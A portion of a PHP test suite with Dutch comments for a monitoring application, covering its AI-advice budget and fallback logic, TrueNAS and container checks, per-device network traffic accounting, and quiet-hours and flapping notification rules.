[, , $rb] = Ai::request(['provider' => 'openai', 'url' => 'x', 'key' => 'k', 'model' => 'o3-2025-04-16', 'max_tokens' => 1500], 's', 'p');
[, , $nb] = Ai::request(['provider' => 'openai', 'url' => 'x', 'key' => 'k', 'model' => 'gpt-4.1-mini', 'max_tokens' => 1500], 's', 'p');
ok($rb['max_completion_tokens'] > 1500 && ($rb['reasoning_effort'] ?? '') === 'low' && $nb['max_completion_tokens'] === 1500 && !isset($nb['reasoning_effort']),
    'redeneermodel (o3) krijgt ruimte om na te denken en weinig denkwerk; een gewoon model niet');
$noAns = false;
[$pt, , , $ps] = Ai::parse('openai', ['choices' => [['message' => ['content' => ''], 'finish_reason' => 'length']]]);
ok($pt === '' && $ps === 'length' && Ai::parse('gemini', ['candidates' => [['content' => ['parts' => [['text' => 'denk', 'thought' => true], ['text' => 'antwoord']]]]]])[0] === 'antwoord',
    'antwoord lezen: lege tekst met de reden, denkstappen van Gemini weggelaten');
ok(Ai::suggestModel(Ai::sortModels(['o4-mini-2025-04-16', 'o3', 'gpt-5-mini', 'gpt-5'])) === 'gpt-5-mini' && Ai::suggestModel(Ai::sortModels(['gemini-2.5-pro', 'gemini-2.5-flash'])) === 'gemini-2.5-flash',
    'modellen ophalen: zonder datum eerst, voorstel een zuinig model (niet "gemini" als mini)');

// 1.173.0: AI-advies: oordeel, samenvatting, kosten, tegoed, budget met terugvallen op Ollama, niet twee keer betalen, geheugen
$ans = "### Wat is er aan de hand\nDe dienst ligt stil.\n### Waarschijnlijke oorzaak\nDe schijf is vol. Daardoor start hij niet.\n### Oplossing\n1. Ruim op.";
ok(Ai::verdict("OORDEEL: onschuldig\nREDEN: Een update.") === 'benign' && Ai::verdict('VERDICT: suspicious') === 'suspect' && Ai::verdict('OORDEEL: **echt**') === 'real' && Ai::verdict('weet niet') === null
    && Ai::reason("OORDEEL: verdacht\nREDEN: Onbekend IP op poort 22.") === 'Onbekend IP op poort 22.' && Ai::summary($ans) === 'De schijf is vol.' && Ai::section($ans, ['Oplossing']) === '1. Ruim op.',
    'AI: oordeel en reden uit het antwoord, samenvatting = de oorzaak in één zin, een kopje uit het antwoord');
Ai::saveCost(['grok|ci-model' => [2, 10], 'ollama|x' => [1, 1], 'nep|y' => [1, 1], 'grok|bad model!' => [1, 1]], ['grok' => ['amount' => 3, 'since' => date('Y-m-d')], 'ollama' => ['amount' => 5]]);
$pr = json_decode((string) setting('ai_prices'), true);
ok(array_keys($pr) === ['grok|ci-model'] && Ai::costOf('grok', 'ci-model', 1000000, 100000) === 3.0 && Ai::costOf('grok', 'onbekend', 10, 10) === null && Ai::costOf('ollama', 'x', 10, 10) === 0.0
    && array_keys(json_decode((string) setting('ai_credit'), true)) === ['grok'],
    'AI: prijzen alleen voor cloudmodellen met een geldige naam; kosten uitgerekend; Ollama gratis; tegoed alleen bij een cloudaanbieder');
foreach (['ai_on' => '1', 'ai_provider' => 'grok', 'ai_grok_key' => 'xai-ci', 'ai_grok_model' => 'ci-model', 'ai_ollama_model' => 'ci-ollama', 'ai_budget_month' => '1', 'ai_fallback' => '1', 'ai_cache' => '1'] as $k => $v) {
    save_setting($k, $v);
}
q("INSERT INTO ai_advice (kind, ref_id, status, provider, model, cost, created_at, done_at) VALUES ('check', 999999, 'done', 'grok', 'ci-model', 1.5, NOW(), NOW())");
$cr = Ai::credits()['grok'] ?? null;
[$rc, $rn] = Ai::route();
save_setting('ai_fallback', '0');
$stop = null;
try { Ai::route(); } catch (RuntimeException $e) { $stop = $e->getMessage(); }
save_setting('ai_fallback', '1');
ok($cr && abs($cr['left'] - 1.5) < 0.001 && $cr['pct'] === 50 && $rc['provider'] === 'ollama' && str_contains((string) $rn, 'Ollama') && $stop !== null && str_contains($stop, 'budget'),
    'AI: tegoed min de kosten; maandbudget op → naar Ollama (met de reden), zonder terugvallen stopt het');
q("INSERT INTO hosts (name, address, mode) VALUES ('ai-host2', '192.0.2.51', 'remote')");
$aiH2 = (int) db()->lastInsertId();
q("INSERT INTO checks (host_id, type, name, target, status, last_message, problem_since) VALUES (?, 'tcp', 'SSH', '22', 2, 'Poort 22 dicht', NOW() - INTERVAL 1 HOUR)", [$aiH2]);
$aiC2 = (int) db()->lastInsertId();
$a1 = Ai::ask('check', $aiC2, 'ci');
q("UPDATE ai_advice SET status = 'done', answer = ? WHERE id = ?", [$ans, $a1['id']]);
$a2 = Ai::ask('check', $aiC2, 'ci');
Ai::feedback((int) $a1['id'], 1, true, 'ci');
$mem = (new ReflectionMethod(Ai::class, 'memory'))->invoke(null, 'check', $aiC2, 0);
q("UPDATE checks SET problem_since = NOW() + INTERVAL 1 MINUTE WHERE id = ?", [$aiC2]);   // een nieuwe storing
$a3 = Ai::ask('check', $aiC2, 'ci');
ok($a1['provider'] === 'ollama' && str_contains((string) $a1['note'], 'budget') && $a2['id'] === $a1['id'] && $a3['id'] !== $a1['id']
    && str_contains($mem, 'loste het op') && str_contains($mem, 'Ruim op'),
    'AI: dezelfde storing = hetzelfde advies, een nieuwe storing een nieuw; feedback gaat als geheugen mee bij de volgende vraag');
$blk = false;
save_setting('ai_report', '0');
try { Ai::ask('report', 1, 'ci'); } catch (RuntimeException $e) { $blk = true; }
ok($blk, 'AI: een extra die uit staat (verslag) kan niet gevraagd worden');
q('DELETE FROM ai_advice');
q('DELETE FROM hosts WHERE id = ?', [$aiH2]);
foreach (['ai_on' => '0', 'ai_provider' => 'ollama', 'ai_budget_month' => '0', 'ai_report' => '1', 'ai_prices' => '{}', 'ai_credit' => '{}'] as $k => $v) {
    save_setting($k, $v);
}

// 1.174.0: TrueNAS SCALE: herkennen, uitlezen (meldingen, taken, apps, update, temperatuur), kwetsbaarheden en IDS-blokkeren
q("INSERT INTO hosts (name, address, mode, agent_seen, agent_version) VALUES ('ci-truenas', '192.0.2.60', 'agent', NOW(), '1.77.0')");
$tnH = (int) db()->lastInsertId();
$tnSt = db()->prepare('INSERT INTO agent_data (host_id, metric, value, updated_at) VALUES (?, ?, ?, ?) ON DUPLICATE KEY UPDATE value = VALUES(value), updated_at = VALUES(updated_at)');
$tnIsBefore = Truenas::is($tnH);
$tnSt->execute([$tnH, 'cfg', json_encode(['sched' => 'truenas']), now()]);
Truenas::fromAgent(['id' => $tnH], ['version' => 'TrueNAS-27.0.0', 'at' => time(),
    'alerts' => [['level' => 'CRITICAL', 'formatted' => 'Pool <b>tank</b> is DEGRADED', 'dismissed' => false], ['level' => 'WARNING', 'formatted' => 'weg', 'dismissed' => true]],
    'repl' => [['id' => 1, 'name' => 'naar backup', 'enabled' => true, 'state' => ['state' => 'ERROR', 'error' => 'No route to host']]],
    'snap' => [['id' => 2, 'dataset' => 'tank', 'enabled' => true, 'state' => ['state' => 'FINISHED']]], 'cloud' => [], 'rsync' => [],
    'apps' => [['name' => 'plex', 'state' => 'RUNNING', 'upgrade_available' => true], ['name' => 'nc', 'state' => 'STOPPED']],
    'temps' => ['sda' => 41, 'sdb' => 62], 'update' => ['status' => 'AVAILABLE', 'version' => '27.0.1']], $tnSt, now());
$tnHost = q('SELECT * FROM hosts WHERE id = ?', [$tnH])->fetch();
$tc = static fn($m, $t = '', $w = null, $c = null) => Truenas::check(['metric' => $m, 'target' => $t, 'warn_threshold' => $w, 'crit_threshold' => $c], $tnHost);
[$aS, , $aM] = $tc('alerts');
[$tS, , $tM] = $tc('tasks');
[$apS] = $tc('apps');
[$ap1S] = $tc('apps', 'nc');
[$uS] = $tc('update');
[$teS, $teV] = $tc('temp', '', 50, 60);
ok(!$tnIsBefore && Truenas::is($tnH) && $aS === STATUS_CRIT && str_contains($aM, 'Pool tank is DEGRADED') && !str_contains($aM, 'weg')
    && $tS === STATUS_CRIT && str_contains($tM, 'No route to host') && $apS === STATUS_OK && $ap1S === STATUS_CRIT && $uS === STATUS_WARN && $teS === STATUS_CRIT && $teV === 62.0,
    'TrueNAS: herkend; CRITICAL-melding (weggeklikte niet), mislukte replicatie, gestopte app alleen als je hem apart bewaakt, update = WARNING, warmste schijf telt');
$deb = Vulns::derivedEcosystem('truenas', 'TrueNAS 27.0.0-RC.1', '', [['base-files', '13.8+deb13u1'], ['bash', '5.2']]);
$noUbuntu = Vulns::derivedEcosystem('pop', 'Pop!_OS', 'ubuntu debian', [['base-files', '13ubuntu10']]);
q('UPDATE hosts SET truenas_fw = 1 WHERE id = ?', [$tnH]);
$tnLines = Ids::agentLines($tnH);
ok($deb === 'Debian:13' && $noUbuntu === null && Vulns::upgradeBlocked($tnHost) !== null && str_contains((string) Vulns::upgradeBlocked($tnHost), 'TrueNAS')
    && in_array("0\ttruenas_fw\t1", $tnLines, true),
    'TrueNAS: kwetsbaarheden als de Debian eronder (base-files), Ubuntu-achtigen niet; nooit bijwerken met apt; blokkeren toegestaan = regel voor de agent');
// 1.176.0: containers: Running / Failed / Stopped / Paused, Stopped (netjes, exitcode 0) is WARNING; overzicht en popup-extra's
$cs = static fn($st, $code = 0, $health = '') => Checks::containerState(['state' => $st, 'exit_code' => $code, 'health' => $health]);
$ctC = ['id' => 0, 'type' => 'container', 'target' => 'web', 'metric' => 'status', 'warn_threshold' => null, 'crit_threshold' => null, 'options' => null];
$tnSt->execute([$tnH, 'podman', json_encode(['version' => '5.2', 'images_size' => 1e9, 'volumes_size' => 2e9, 'reclaimable' => 5e8, 'pods' => []]), now()]);
$ctRun = static function (array $c) use ($tnSt, $tnH, $ctC, $tnHost) { $tnSt->execute([$tnH, 'container:web', json_encode(['name' => 'web', 'user' => 'root', 'image' => 'nginx'] + $c), now()]); return Checks::run($ctC, $tnHost); };
$rStop = $ctRun(['state' => 'exited', 'exit_code' => 0]);
$rFail = $ctRun(['state' => 'exited', 'exit_code' => 137]);
$rSick = $ctRun(['state' => 'running', 'health' => 'unhealthy']);
$rOk = $ctRun(['state' => 'running', 'started' => time() - 3600, 'cpu' => 1.5, 'mem' => 1e8, 'mem_limit' => 5e8]);
$ov = Containers::overview();
$ovH = array_values(array_filter($ov['hosts'], fn($h) => $h['id'] === $tnH))[0] ?? null;
ok($cs('running') === 'running' && $cs('running', 0, 'unhealthy') === 'failed' && $cs('exited') === 'stopped' && $cs('exited', 1) === 'failed' && $cs('paused') === 'paused' && $cs('dead') === 'failed' && $cs('created') === 'stopped'
    && $rStop['status'] === STATUS_WARN && ($rStop['cstate'] ?? '') === 'stopped' && $rFail['status'] === STATUS_CRIT && ($rFail['cstate'] ?? '') === 'failed' && str_contains($rFail['message'], 'OOM')
    && $rSick['status'] === STATUS_CRIT && $rOk['status'] === STATUS_OK && ($rOk['cstate'] ?? '') === 'running'
    && $ovH && count($ovH['containers']) === 1 && $ovH['containers'][0]['state'] === 'running' && $ovH['containers'][0]['mem_pct'] === 20.0,
    'containers: Running/Failed/Stopped/Paused, netjes gestopt = WARNING, foutcode of ongezond = CRITICAL; overzicht met geheugen in procenten');
// 1.398.0: CPU van een container als deel van de hele machine (podman: 100% = één core)
$tnSt->execute([$tnH, 'cpu', json_encode(['pct' => 30.0, 'load' => [1, 1, 1], 'cores' => 4]), now()]);
$ctCpu = $ctRun(['state' => 'running', 'started' => time() - 3600, 'cpu' => 110.5, 'mem' => 1e8, 'mem_limit' => 5e8]);
$ctCpuC = Checks::run(['metric' => 'cpu', 'warn_threshold' => 80, 'crit_threshold' => 95] + $ctC, $tnHost);
ok(Checks::containerCpu(110.5, $tnHost) === [27.6, 4] && Checks::containerCpu(50.0, []) === [50.0, 0]
    && $ctCpuC['status'] === STATUS_OK && (float) $ctCpuC['value'] === 27.6 && str_contains($ctCpuC['message'], '4 cores') && $ctCpu['status'] === STATUS_OK,
    'container: 110% CPU op een machine met 4 cores is 27,6% van de machine, geen critical');
q("INSERT INTO checks (host_id, type, target, name, interval_sec, status, status_since, status_streak) VALUES (?, 'container', 'web', 'web', 60, 2, NOW() - INTERVAL 10 MINUTE, 3)", [$tnH]);
$ctId = (int) db()->lastInsertId();
q("INSERT INTO status_changes (check_id, from_status, to_status, message, created_at) VALUES (?, 0, 2, 'x', NOW() - INTERVAL 2 DAY), (?, 2, 0, 'y', NOW() - INTERVAL 2 DAY + INTERVAL 30 MINUTE), (?, 0, 2, 'z', NOW() - INTERVAL 10 MINUTE)", [$ctId, $ctId, $ctId]);
q("INSERT INTO results (check_id, status, value, created_at) VALUES (?, 0, 1, NOW() - INTERVAL 2 HOUR), (?, 2, 1, NOW() - INTERVAL 5 MINUTE)", [$ctId, $ctId]);
$ex = CheckInfo::extra(q('SELECT * FROM checks WHERE id = ?', [$ctId])->fetch());
ok($ex['counts']['n24'] === 2 && $ex['counts']['f24'] === 1 && $ex['outages']['count'] === 2 && $ex['outages']['mttr'] === 1800 && $ex['notify']['streak'] === 3
    && ($ex['detail']['kind'] ?? '') === 'container' && $ex['detail']['state'] === 'running',
    'popup van een check: hoe vaak gecheckt, storingen en hersteltijd over 30 dagen, melden na N, details van de container');
// 1.186.0: verkeer per apparaat: verschil van de tellers per uur en per dag, teller terug = opnieuw verbonden, ongewoon veel en 's nachts
q("DELETE FROM net_devices WHERE mac IN ('ee:ee:ee:00:01:86', 'ee:ee:ee:00:01:87')");
q("INSERT INTO net_devices (mac, ip, kind, status, info, first_seen, last_seen) VALUES ('ee:ee:ee:00:01:86', '10.186.0.1', 'camera', 'known', '{}', NOW(), NOW()), ('ee:ee:ee:00:01:87', '10.186.0.2', 'iot', 'known', '{}', NOW(), NOW())");
$trA = (int) q("SELECT id FROM net_devices WHERE mac = 'ee:ee:ee:00:01:86'")->fetchColumn();
$trB = (int) q("SELECT id FROM net_devices WHERE mac = 'ee:ee:ee:00:01:87'")->fetchColumn();
$trT0 = strtotime(date('Y-m-d 10:02:00'));
$trSeq = [[1000, 500, 0, 0], [6000, 2500, 300, 100], [800, 200, 400, 150]];   // A: +5000/+2000, dan teller terug (opnieuw verbonden)
foreach ($trSeq as $i => [$aRx, $aTx, $bRx, $bTx]) {
    NetTraffic::$fetch = fn() => ['EE:EE:EE:00:01:86' => ['rx' => $aRx, 'tx' => $aTx], 'ee:ee:ee:00:01:87' => ['rx' => $bRx, 'tx' => $bTx]];
    NetTraffic::poll($trT0 + $i * 300);
}
NetTraffic::$fetch = null;
$trH = q('SELECT device_id, rx, tx FROM net_traffic WHERE device_id IN (?, ?) ORDER BY device_id', [$trA, $trB])->fetchAll(PDO::FETCH_UNIQUE);
$trD = q('SELECT rx, tx FROM net_traffic_day WHERE device_id = ?', [$trA])->fetch();
// ongewoon: 10 dagen 50 MB upload, gisteren 1 GB; 's nachts 100 MB terwijl het 's nachts stil is
$yday = date('Y-m-d', strtotime('yesterday'));
for ($i = 2; $i <= 11; $i++) {
    q('INSERT INTO net_traffic_day (device_id, day, rx, tx) VALUES (?, CURDATE() - INTERVAL ? DAY, 20000000, 50000000), (?, CURDATE() - INTERVAL ? DAY, 1000, 1000)', [$trA, $i, $trB, $i]);
}
q('INSERT INTO net_traffic_day (device_id, day, rx, tx) VALUES (?, ?, 30000000, 1000000000), (?, ?, 100000000, 1000)', [$trA, $yday, $trB, $yday]);
q('INSERT INTO net_traffic (device_id, hour, rx, tx) VALUES (?, ?, 100000000, 0)', [$trB, $yday . ' 03:00:00']);
q('DELETE FROM net_events WHERE device_id IN (?, ?)', [$trA, $trB]);
$trN = NetTraffic::daily($yday);
$trEv = q('SELECT device_id, kind, detail FROM net_events WHERE device_id IN (?, ?) ORDER BY id', [$trA, $trB])->fetchAll();
ok((int) $trH[$trA]['rx'] === 5800 && (int) $trH[$trA]['tx'] === 2200 && (int) $trH[$trB]['rx'] === 400 && (int) $trH[$trB]['tx'] === 150
    && (int) $trD['rx'] === 5800 && NetTraffic::delta(100, 50, 300) === 50 && NetTraffic::delta(0, PHP_INT_MAX >> 1, 300) === 0
    && $trN === 2 && $trEv[0]['kind'] === 'traffic' && (int) $trEv[0]['device_id'] === $trA && json_decode($trEv[0]['detail'], true)['dir'] === 'up'
    && $trEv[1]['kind'] === 'traffic_night' && (int) $trEv[1]['device_id'] === $trB && NetTraffic::human(1500000) === '1,5 MB',
    'verkeer: verschil per uur en dag, teller terug telt vanaf nul, onmogelijke sprong genegeerd, ongewoon veel upload en verkeer \'s nachts');
// 1.399.0: loopt de dagtelling nog eens (bv. bij de wissel naar de Standby), dan geen tweede voorval
$trN2 = NetTraffic::daily($yday);
ok($trN2 === 0 && (int) q('SELECT COUNT(*) FROM net_events WHERE device_id IN (?, ?)', [$trA, $trB])->fetchColumn() === 2
    && NetTraffic::eventKnown($trA, 'traffic', $yday, 'up') && !NetTraffic::eventKnown($trA, 'traffic', $yday, 'down'),
    'verkeer: dagtelling twee keer geeft hetzelfde voorval maar één keer');
// 1.187.0: check Verkeer, internetlijn per maand met datalimiet (som van de apparaten zonder gateway), rapport
NetTraffic::$fetch = fn() => [];
q('INSERT INTO net_counters (device_id, rx, tx, rate_rx, rate_tx, at) VALUES (?, 0, 0, 2500000, 500000, ?) ON DUPLICATE KEY UPDATE rate_rx = 2500000, rate_tx = 500000, at = VALUES(at)', [$trA, time()]);
q('INSERT INTO net_traffic_day (device_id, day, rx, tx) VALUES (?, CURDATE(), 3000000000, 1500000000) ON DUPLICATE KEY UPDATE rx = 3000000000, tx = 1500000000', [$trA]);
$tcHost = ['address' => '10.186.0.1'];
$tcRate = NetTraffic::check(['target' => '', 'metric' => 'rate', 'warn_threshold' => 10, 'crit_threshold' => 50], $tcHost);
$tcUp = NetTraffic::check(['target' => 'ee:ee:ee:00:01:86', 'metric' => 'up_day', 'warn_threshold' => 1, 'crit_threshold' => 5], $tcHost);
$tcNone = NetTraffic::check(['target' => '10.9.9.9', 'metric' => 'rate', 'warn_threshold' => 1, 'crit_threshold' => 2], $tcHost);
q('DELETE FROM net_wan_day');
NetTraffic::wanUpdate();
$wmUsed = NetTraffic::wanMonth()['rx'] + NetTraffic::wanMonth()['tx'];
save_setting('net_wan_cap_gb', (string) round($wmUsed / 0.9 / 1e9, 3));   // 90% gebruikt
save_setting('net_wan_cap_alert', '');
$wm = NetTraffic::wanMonth();
NetTraffic::capCheck();
$capAlert = json_decode((string) setting('net_wan_cap_alert', ''), true) ?: [];
$rep = NetTraffic::report(date('Y-m-d'), date('Y-m-d'));
save_setting('net_wan_cap_gb', '');
NetTraffic::$fetch = null;
ok($tcRate['status'] === STATUS_WARN && abs((float) $tcRate['value'] - 24.0) < 0.01 && $tcUp['status'] === STATUS_WARN && abs((float) $tcUp['value'] - 1.5) < 0.01
    && $tcNone['status'] === STATUS_UNKNOWN && $wm['src'] === 'devices' && $wm['rx'] >= 3000000000 && $wm['cap'] > $wmUsed
    && ($capAlert[80] ?? '') === date('Y-m') && ($capAlert[100] ?? '') === '' && $rep['top'][0]['rx'] >= 3000000000,
    'check verkeer: snelheid en upload vandaag met drempels, onbekend apparaat; internetlijn uit de som van de apparaten, 80% van de datalimiet gemeld; top in het rapport');
// 1.189.0: stille-urenprofielen: check → server → eigen groep → soort → algemeen, nooit stil, critical door, periode, Nu stil
Quiet::migrate();
$qAll = ['from' => '00:00', 'to' => '00:00', 'days' => [1, 2, 3, 4, 5, 6, 7]];   // de hele dag, elke dag
$qNight = Quiet::saveProfile(null, ['name' => 'Test nacht', 'windows' => [$qAll]]);
$qCrit = Quiet::saveProfile(null, ['name' => 'Test crit door', 'windows' => [$qAll], 'crit' => 1]);
$qPast = Quiet::saveProfile(null, ['name' => 'Test vakantie', 'windows' => [], 'date_from' => '2020-01-01', 'date_to' => '2020-01-07']);
$qOldGlobal = setting('quiet_global', '');
save_setting('quiet_global', (string) $qNight);
Quiet::reset();
q("INSERT INTO hosts (name, address, mode, enabled, grp, kind) VALUES ('Q-host', '10.189.0.1', 'remote', 1, 'Q-groep', 'camera')");
$qH = (int) db()->lastInsertId();
$qC = Templates::insertCheck($qH, ['type' => 'ping', 'target' => '', 'name' => 'Q-ping']);
$qCheck = fn() => q('SELECT c.*, c.host_id AS hid FROM checks c WHERE c.id = ?', [$qC])->fetch();
$qs = [];
Quiet::reset(); $qs[] = Quiet::forCheck($qCheck())['src'];                          // algemeen
Quiet::setGroup('kind:camera', 'never'); $qs[] = Quiet::forCheck($qCheck())['src'];  // soort apparaat
Quiet::setGroup('grp:Q-groep', 'p:' . $qCrit); $qs[] = Quiet::forCheck($qCheck())['src'];   // eigen groep gaat voor de soort
q('UPDATE hosts SET quiet = ? WHERE id = ?', ['p:' . $qPast, $qH]); Quiet::reset(); $qs[] = Quiet::forCheck($qCheck())['src'];
$qPastOff = Quiet::until(Quiet::forCheck($qCheck())) === null;                       // periode voorbij: niet stil
q('UPDATE checks SET quiet = ? WHERE id = ?', [json_encode(['mode' => 'never']), $qC]); Quiet::reset(); $qs[] = Quiet::forCheck($qCheck())['src'];
$qNever = Quiet::holds($qCheck(), STATUS_WARN);
q('UPDATE checks SET quiet = NULL WHERE id = ?', [$qC]);
q('UPDATE hosts SET quiet = NULL WHERE id = ?', [$qH]); Quiet::reset();
$qHoldWarn = Quiet::holds($qCheck(), STATUS_WARN);
$qHoldCrit = Quiet::holds($qCheck(), STATUS_CRIT);                                  // eigen groep: critical komt door
Quiet::setNow('check', $qC, time() + 3600);
$qNow = Quiet::forCheck($qCheck());
$qNowCrit = Quiet::holds($qCheck(), STATUS_CRIT);                                   // Nu stil: ook critical stil
Quiet::deleteProfile($qCrit);
$qAfterDel = (string) q("SELECT COUNT(*) FROM quiet_groups WHERE gkey = 'grp:Q-groep'")->fetchColumn();
ok($qs === ['global', 'kind', 'grp', 'host', 'check'] && $qPastOff && !$qNever && $qHoldWarn && !$qHoldCrit
    && $qNow['src'] === 'check_now' && $qNowCrit && $qAfterDel === '0'
    && NotifyRules::cleanQuietOwn(['mode' => 'profile', 'id' => $qNight]) === ['mode' => 'profile', 'id' => $qNight] && NotifyRules::cleanQuietOwn(['mode' => 'profile', 'id' => 999999]) === null,
    'stille uren: algemeen, soort, eigen groep (gaat voor), server, check; periode voorbij = niet stil; nooit stil; critical door; Nu stil gaat voor alles; profiel weg = volgt weer');
// 1.278.0: altijd stil (server of check), ook critical; nooit stil bij de check gaat voor; geen samenvatting achteraf
Quiet::setNow('check', $qC, null);
q('UPDATE hosts SET quiet = ? WHERE id = ?', [Quiet::cleanVal('mute'), $qH]); Quiet::reset();
$mq = Quiet::forCheck($qCheck());
$mSum = Quiet::summary($mq);
$mHoldCrit = Quiet::holds($qCheck(), STATUS_CRIT);
$mUntil = NotifyRules::quietUntil(NotifyRules::quietFor($qCheck())) !== null;
q('UPDATE checks SET quiet = ? WHERE id = ?', [json_encode(NotifyRules::cleanQuietOwn(['mode' => 'never'])), $qC]); Quiet::reset();
$mNeverWins = !Quiet::holds($qCheck(), STATUS_CRIT);
q('UPDATE checks SET quiet = ? WHERE id = ?', [json_encode(NotifyRules::cleanQuietOwn(['mode' => 'mute'])), $qC]); Quiet::reset();
$mCheck = Quiet::forCheck($qCheck());
ok(!empty($mq['mute']) && $mq['src'] === 'host' && $mSum['mute'] && $mSum['now'] === null && $mHoldCrit && $mUntil && $mNeverWins
    && !empty($mCheck['mute']) && $mCheck['src'] === 'check' && Quiet::cleanVal('mute') === 'mute',
    'altijd stil: bij server en check, ook critical stil, zonder eindtijd; nooit stil bij de check gaat voor de server');
// flappen: wisselingen tellen, begin onthouden; altijd stil: de wachtrij levert niets en er komt niets "na de stille uren"
$mSel = (new ReflectionClass('Monitor'))->getConstant('CHECK_SELECT');
$mProc = new ReflectionMethod('Monitor', 'process');
$mProc->setAccessible(true);
q('DELETE FROM results WHERE check_id = ?', [$qC]);
foreach ([2, 0, 2, 0, 2, 0] as $st) {
    $mProc->invoke(null, q($mSel . ' WHERE c.id = ?', [$qC])->fetch(), ['status' => $st, 'value' => null, 'message' => 'test']);
}
$mFl = q('SELECT flapping_since, flap_last_start, flap_changes FROM checks WHERE id = ?', [$qC])->fetch();
q("INSERT INTO notify_queue (host_id, check_id, status, event, previous, title, message, priority, value) VALUES (?, ?, 2, 'problem', 0, 't', 'm', 0, NULL)", [$qH, $qC]);
$mTake = new ReflectionMethod('Monitor', 'takeQueued');
$mTake->setAccessible(true);
$mTaken = $mTake->invoke(null, $qH);
$mHeld = q('SELECT quiet_held FROM checks WHERE id = ?', [$qC])->fetchColumn();
ok($mFl['flapping_since'] !== null && $mFl['flap_last_start'] !== null && (int) $mFl['flap_changes'] >= 4 && $mTaken === [] && $mHeld === null
    && (int) q('SELECT COUNT(*) FROM notify_queue WHERE check_id = ?', [$qC])->fetchColumn() === 0,
    'flappen: begin en aantal wisselingen bewaard; altijd stil: niets verstuurd en niets bewaard voor na de stille uren');
q('DELETE FROM notify_queue WHERE check_id = ?', [$qC]);
// 1.399.0: één bericht per flap-periode: FLAPPEND, daarna stil (alleen een eerste CRITICAL), tot STABIEL
q('UPDATE hosts SET quiet = NULL WHERE id = ?', [$qH]);
q('UPDATE checks SET quiet = NULL, flapping_since = NULL, flap_notified = NULL, flap_ended_at = NULL, notified_status = 0, notified_at = NULL, status = 0, notify_fails = 1, acked_at = NULL WHERE id = ?', [$qC]);
Quiet::reset();
q('DELETE FROM results WHERE check_id = ?', [$qC]);
foreach ([1, 0, 1, 0, 1, 0, 1, 0, 1, 0] as $st) {
    $mProc->invoke(null, q($mSel . ' WHERE c.id = ?', [$qC])->fetch(), ['status' => $st, 'value' => null, 'message' => 'test']);
}
$fpEv = q('SELECT event FROM notify_queue WHERE check_id = ? ORDER BY id', [$qC])->fetchAll(PDO::FETCH_COLUMN);
$mProc->invoke(null, q($mSel . ' WHERE c.id = ?', [$qC])->fetch(), ['status' => 2, 'value' => null, 'message' => 'test']);
$mProc->invoke(null, q($mSel . ' WHERE c.id = ?', [$qC])->fetch(), ['status' => 0, 'value' => null, 'message' => 'test']);
$mProc->invoke(null, q($mSel . ' WHERE c.id = ?', [$qC])->fetch(), ['status' => 2, 'value' => null, 'message' => 'test']);
$fpEv2 = q('SELECT event FROM notify_queue WHERE check_id = ? ORDER BY id', [$qC])->fetchAll(PDO::FETCH_COLUMN);
ok($fpEv === ['flap'] && $fpEv2 === ['flap', 'problem'] && Monitor::flapRecent(date('Y-m-d H:i:s', time() - 600), time()) && !Monitor::flapRecent(date('Y-m-d H:i:s', time() - 4000), time()) && !Monitor::flapRecent(null, time()),
    'flappen: één bericht (FLAPPEND), dan stil; alleen de eerste CRITICAL komt nog door; opnieuw flappen binnen een uur is dezelfde periode');
q('DELETE FROM notify_queue WHERE check_id = ?', [$qC]);
// 1.278.1: isoleren gaat altijd via alle kanalen, ook tijdens stille uren; een gewone systeemmelding wacht
Quiet::reset();
Monitor::sysInfo('sec', $qH, 'Q-host', 'T-gewoon', fn() => 'gewoon');
$isoPlain = (string) q("SELECT message FROM alerts WHERE title = 'T-gewoon' ORDER BY id DESC LIMIT 1")->fetchColumn();
Monitor::sysInfo('isolate', $qH, 'Q-host', 'T-iso', fn() => 'iso', force: 1);
$isoForced = (string) q("SELECT message FROM alerts WHERE title = 'T-iso' ORDER BY id DESC LIMIT 1")->fetchColumn();
ok(NotifyRules::quietUntil(NotifyRules::quietGlobal()) !== null && str_contains($isoPlain, t('stille uren')) && $isoForced !== '' && !str_contains($isoForced, t('stille uren')),
    'isoleren: altijd via alle kanalen, ook tijdens stille uren (een gewone systeemmelding wacht)');
q("DELETE FROM alerts WHERE title IN ('T-gewoon', 'T-iso')");
// 1.399.0: dezelfde login uit twee rapporten in dezelfde seconde: één keer op de pagina Meldingen
Monitor::sysInfo('sec', $qH, 'Q-host', 'T-login', fn() => 'van 10.0.0.9');
Monitor::sysInfo('sec', $qH, 'Q-host', 'T-login', fn() => 'van 10.0.0.9');
Monitor::sysInfo('sec', $qH, 'Q-host', 'T-login', fn() => 'van 10.0.0.10');
ok((int) q("SELECT COUNT(*) FROM alerts WHERE title = 'T-login'")->fetchColumn() === 2, 'info-melding: precies dezelfde binnen een minuut niet nog eens (een andere tekst wel)');
q("DELETE FROM alerts WHERE title = 'T-login'");
q('DELETE FROM checks WHERE id = ?', [$qC]);
q('DELETE FROM hosts WHERE id = ?', [$qH]);
Quiet::setGroup('kind:camera', null);
Quiet::deleteProfile($qNight);
Quiet::deleteProfile($qPast);
save_setting('quiet_global', $qOldGlobal);
Quiet::reset();
// migratie van vóór 1.189.0: algemene stille uren worden "Standaard" (★), eigen vensters van een check een eigen profiel
$mgOld = [setting('notify_quiet', ''), setting('quiet_migrated', ''), setting('quiet_global', '')];
save_setting('notify_quiet', json_encode(['on' => true, 'windows' => [['from' => '23:00', 'to' => '07:00', 'days' => [1, 2, 3, 4, 5, 6, 7]]]]));
save_setting('quiet_migrated', '');
q("INSERT INTO hosts (name, address, mode, enabled) VALUES ('Mg-host', '10.189.0.2', 'remote', 1)");
$mgH = (int) db()->lastInsertId();
$mgC = Templates::insertCheck($mgH, ['type' => 'ping', 'target' => '', 'name' => 'Mg-ping', 'quiet' => json_encode(['mode' => 'own', 'windows' => [['from' => '08:00', 'to' => '17:00', 'days' => [1, 2, 3, 4, 5]]]])]);
Quiet::reset();
Quiet::migrate();
$mgQ = json_decode((string) q('SELECT quiet FROM checks WHERE id = ?', [$mgC])->fetchColumn(), true);
$mgG = Quiet::profiles()[(int) setting('quiet_global', '')] ?? null;
$mgP = Quiet::profiles()[(int) ($mgQ['id'] ?? 0)] ?? null;
ok(($mgQ['mode'] ?? '') === 'profile' && $mgG && $mgG['name'] === 'Standaard' && $mgG['windows'][0]['from'] === '23:00' && $mgP && $mgP['windows'][0]['from'] === '08:00'
    && str_contains($mgP['name'], 'Mg-ping'), 'stille uren na de update: algemeen wordt profiel Standaard (★), eigen vensters van een check een eigen profiel');
foreach ([(int) setting('quiet_global', ''), (int) ($mgQ['id'] ?? 0)] as $mgId) {
    Quiet::deleteProfile($mgId);
}
